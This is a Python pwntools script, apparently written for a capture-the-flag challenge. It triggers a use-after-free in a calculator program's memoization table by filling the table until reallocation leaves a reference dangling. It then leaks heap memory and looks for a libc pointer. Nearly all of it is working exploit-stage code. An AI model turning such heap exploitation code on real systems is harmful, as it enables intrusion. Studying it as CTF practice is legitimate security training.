#!/usr/bin/env python3
"""
Debug UAF trigger conditions
"""
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

def conn():
    if args.REMOTE:
        return remote('34.162.229.67', 5000)
    else:
        return process('./calc/chall')

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

def main():
    p = conn()

    # Test 1: Original working case
    log.info("=== Test 1: Original '3' then '1+2+3' ===")
    r = send_expr(p, "3")
    log.info(f"'3' -> {r}")

    r = send_expr(p, "1+2+3")
    log.info(f"'1+2+3' -> {r}")
    if r != 6:
        log.success(f"UAF triggered! Got {r} instead of 6")
        leaked = to_unsigned_128(r - 3)  # Subtract left side (1+2=3)
        log.info(f"Leaked (from right ref): {hex(leaked)}")

    # Test 2: Try with more entries
    log.info("\n=== Test 2: Fill more entries ===")
    send_expr(p, "reset")

    # Fill to various sizes and test UAF
    send_expr(p, "99")  # index 0
    for i in range(1, 4):  # size=4, cap=4
        send_expr(p, str(100 + i))

    log.info("size=4, cap=4")

    # "55+66+99" will parse as:
    # right = "99", left = "55+66"
    # getMemo("99") -> 0, ref_right
    # getMemo("55+66") -> new at 4, triggers realloc cap 4->8
    #   AND then recursively: getMemo("66") -> 5, getMemo("55") -> 6
    # ref_right now dangling!

    r = send_expr(p, "55+66+99")
    log.info(f"'55+66+99' -> {r}")
    expected = 55 + 66 + 99
    if r != expected:
        log.success(f"UAF! Expected {expected}, got {r}")
        leaked = to_unsigned_128(r - (55 + 66))
        log.info(f"Leaked: {hex(leaked)}")

    # Test 3: Even longer chain
    log.info("\n=== Test 3: Longer chain at higher capacity ===")
    send_expr(p, "reset")

    # Fill to size=15, cap=16
    send_expr(p, "99")  # index 0
    for i in range(1, 16):
        send_expr(p, str(200 + i))

    log.info("size=16, cap=16")

    # Need expression that triggers getMemo("99") first, then more getMemos
    # "1+2+3+99" parses: right="99", left="1+2+3"
    # getMemo("99") -> 0, ref
    # getMemo("1+2+3") -> 16, realloc cap 16->32
    #   getMemo("3") -> 17
    #   getMemo("1+2") -> 18
    #     getMemo("2") -> 19
    #     getMemo("1") -> 20
    # ref dangling!

    r = send_expr(p, "1+2+3+99")
    log.info(f"'1+2+3+99' -> {r}")
    expected = 1 + 2 + 3 + 99
    if r != expected:
        log.success(f"UAF! Expected {expected}, got {r}")
        leaked = to_unsigned_128(r - (1 + 2 + 3))
        log.info(f"Leaked: {hex(leaked)}")

    # Test 4: Target unsorted bin size (cap=64)
    log.info("\n=== Test 4: Target cap=64 (0x400 chunk) ===")
    send_expr(p, "reset")

    send_expr(p, "99")  # index 0
    for i in range(1, 64):
        send_expr(p, str(300 + i))

    log.info("size=64, cap=64")

    r = send_expr(p, "1+2+3+99")
    log.info(f"'1+2+3+99' -> {r}")
    expected = 1 + 2 + 3 + 99
    if r != expected:
        log.success(f"UAF! Expected {expected}, got {r}")
        leaked = to_unsigned_128(r - (1 + 2 + 3))
        low_64 = leaked & ((1 << 64) - 1)
        high_64 = (leaked >> 64) & ((1 << 64) - 1)
        log.info(f"Low 64: {hex(low_64)}")
        log.info(f"High 64: {hex(high_64)}")
        if low_64 > 0x7f0000000000:
            log.success("Possible libc pointer!")

    p.close()

if __name__ == '__main__':
    main()
